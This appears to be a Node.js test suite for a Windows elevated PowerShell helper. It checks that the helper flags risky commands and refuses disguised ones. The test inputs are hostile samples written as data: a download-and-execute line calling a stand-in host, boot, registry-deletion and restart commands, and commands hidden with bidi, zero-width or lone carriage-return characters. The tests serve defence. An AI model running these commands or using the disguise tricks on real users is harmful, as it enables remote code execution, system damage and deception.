// The elevated helper's pure logic (validation + risk table), exercised through its -SelfTest switch: no dialog, no elevation.
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { spawnSync } from "node:child_process";
import { ROOT } from "./helpers.mjs";

const helper = path.join(ROOT, "windows", "admin", "admin-helper.ps1");
const opts = { skip: process.platform !== "win32" ? "Windows only" : false };

function selfTest(command) {
  const r = spawnSync("powershell.exe", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", helper, "-SelfTest", "-TestCommand", command], { encoding: "utf8", windowsHide: true, timeout: 60000 });
  return JSON.parse(r.stdout);
}

test("an ordinary command is valid and has no known risk", opts, () => {
  const r = selfTest("whoami");
  assert.equal(r.valid, true);
  assert.deepEqual([].concat(r.risks ?? []), []);
});

test("the live-dump incident command is recognised as a freeze/disk risk", opts, () => {
  const r = selfTest("Get-StorageDiagnosticInfo -IncludeLiveDump -DestinationPath C:\\x");
  assert.ok([].concat(r.risks).includes("risk_dump"));
});

test("multiple risks are reported together", opts, () => {
  const r = selfTest("bcdedit /set x; reg delete HKLM\\Foo /f; Restart-Computer");
  for (const k of ["risk_boot", "risk_registry", "risk_restart"]) assert.ok([].concat(r.risks).includes(k), k);
});

test("downloaded/obfuscated code is flagged", opts, () => {
  assert.ok([].concat(selfTest("iex (iwr http://example.test/a.ps1)").risks).includes("risk_download"));
});

test("disguised commands are REFUSED: bidi override, zero-width, control characters", opts, () => {
  for (const [label, text] of [["bidi", `echo safe${String.fromCharCode(0x202e)}evil`], ["zero-width", `who${String.fromCharCode(0x200b)}ami`], ["control", `echo${String.fromCharCode(7)} x`]]) {
    const r = selfTest(text);
    assert.equal(r.valid, false, label);
    assert.match(r.reason, /hidden\/format\/control/);
  }
});

test("more disguises are refused: line/paragraph separators, NBSP, Hangul filler, tag characters, lone CR", opts, () => {
  const cases = [["U+2028", `echo a${String.fromCharCode(0x2028)}echo b`], ["NBSP", `echo${String.fromCharCode(0xa0)}x`], ["Hangul filler", `ec${String.fromCharCode(0x3164)}ho`],
    ["tag char", `echo ${String.fromCodePoint(0xe0041)}x`], ["lone CR", "echo visible\rRemove-Item C:\\x"], ["variation selector", `a${String.fromCharCode(0xfe0f)}b`]];
  for (const [label, text] of cases) assert.equal(selfTest(text).valid, false, label);
  assert.equal(selfTest("echo a\r\necho b").valid, true, "normal CRLF line breaks are fine");
});

test("empty and oversized commands are refused", opts, () => {
  assert.equal(selfTest("   ").valid, false);
  const big = selfTest("a".repeat(9000));
  assert.equal(big.valid, false);
  assert.match(big.reason, /too long/);
});

test("the helper never reads environment variables (hardening rule)", () => {
  // Reading the file is enough: any $env: READ inside the helper reopens the HKCU\Environment injection path.
  // The only allowed use is the single assignment of PSModulePath at the top.
  const src = fs.readFileSync(helper, "utf8").replace(/^\uFEFF/, "");
  const uses = [...src.matchAll(/\$env:(\w+)/gi)].filter((m) => !/#/.test(src.slice(src.lastIndexOf("\n", m.index), m.index)));
  assert.deepEqual(uses.map((m) => m[1].toLowerCase()), ["psmodulepath"], "only the PSModulePath assignment may mention $env:");
});
